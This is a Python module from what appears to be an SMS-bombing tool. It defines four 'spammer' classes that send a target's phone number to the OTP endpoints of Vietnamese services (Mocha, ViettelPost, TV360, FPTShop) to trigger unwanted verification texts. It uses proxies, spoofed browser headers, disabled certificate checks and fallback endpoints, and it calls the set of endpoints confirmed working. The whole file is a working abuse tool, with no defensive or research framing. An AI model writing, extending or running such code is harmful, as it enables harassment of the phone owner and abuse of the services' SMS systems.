"""
Extra VN OTP spammers — simple HTTP API, no browser required.
Sourced and verified from smsnocall.py (4 confirmed working).
"""
import httpx
from loguru import logger
from src.base import BaseSpammer

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0"
TIMEOUT = 12


def _post(url: str, *, json=None, data=None, headers: dict = None, proxy: str = None) -> bool:
    """Simple POST; returns True on HTTP 2xx."""
    base = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "DNT": "1"}
    if headers:
        base.update(headers)
    try:
        with httpx.Client(timeout=TIMEOUT, proxy=proxy, verify=False) as c:
            r = c.post(url, json=json, data=data, headers=base)
            return r.status_code < 400
    except Exception as e:
        logger.debug(f"HTTP error: {e}")
        return False


class MochaSpammer(BaseSpammer):
    name = "Mocha"
    country = "VN"

    def send(self, phone: str) -> bool:
        return _post(
            "https://apivideo.mocha.com.vn/onMediaBackendBiz/mochavideo/getOtp",
            json={"phone": phone, "type": 1},
            headers={
                "origin": "https://mocha.com.vn",
                "referer": "https://mocha.com.vn/",
                "content-type": "application/json",
            },
            proxy=self.get_proxy_url(),
        )


# ── 2. ViettelPost ────────────────────────────────────────────────────────────
class ViettelPostSpammer(BaseSpammer):
    name = "ViettelPost"
    country = "VN"

    def send(self, phone: str) -> bool:
        return _post(
            "https://id.viettelpost.vn/Account/SendOTPByPhone",
            json={"phone": phone},
            headers={
                "origin": "https://viettelpost.vn",
                "referer": "https://viettelpost.vn/",
                "content-type": "application/json",
            },
            proxy=self.get_proxy_url(),
        )


# ── 3. TV360 (Viettel TV) ─────────────────────────────────────────────────────
class Tv360Spammer(BaseSpammer):
    name = "TV360"
    country = "VN"

    def send(self, phone: str) -> bool:
        return _post(
            "https://tv360.vn/public/v1/auth/get-otp-login",
            json={"msisdn": phone},
            headers={
                "origin": "https://tv360.vn",
                "referer": "https://tv360.vn/login",
                "content-type": "application/json",
                "tz": "Asia/Bangkok",
            },
            proxy=self.get_proxy_url(),
        )


# ── 4. FPTShop ────────────────────────────────────────────────────────────────
class FptShopSpammer(BaseSpammer):
    name = "FPTShop"
    country = "VN"

    def send(self, phone: str) -> bool:
        # Try primary endpoint
        ok = _post(
            "https://papi.fptshop.com.vn/gw/is/user/new-send-verification",
            json={"fromSys": "WEBKHICT", "otpType": "0", "phoneNumber": phone},
            headers={
                "origin": "https://fptshop.com.vn",
                "referer": "https://fptshop.com.vn/",
                "content-type": "application/json",
                "apptenantid": "E6770008-4AEA-4EE6-AEDE-691FD22F5C14",
                "order-channel": "1",
                "cache-control": "no-cache",
            },
            proxy=self.get_proxy_url(),
        )
        if ok:
            return True
        # Fallback: alternative path
        return _post(
            "https://papi.fptshop.com.vn/gw/is/user/send-verification",
            json={"fromSys": "WEBKHICT", "otpType": "0", "phoneNumber": phone},
            headers={
                "origin": "https://fptshop.com.vn",
                "referer": "https://fptshop.com.vn/",
                "content-type": "application/json",
                "apptenantid": "E6770008-4AEA-4EE6-AEDE-691FD22F5C14",
            },
            proxy=self.get_proxy_url(),
        )

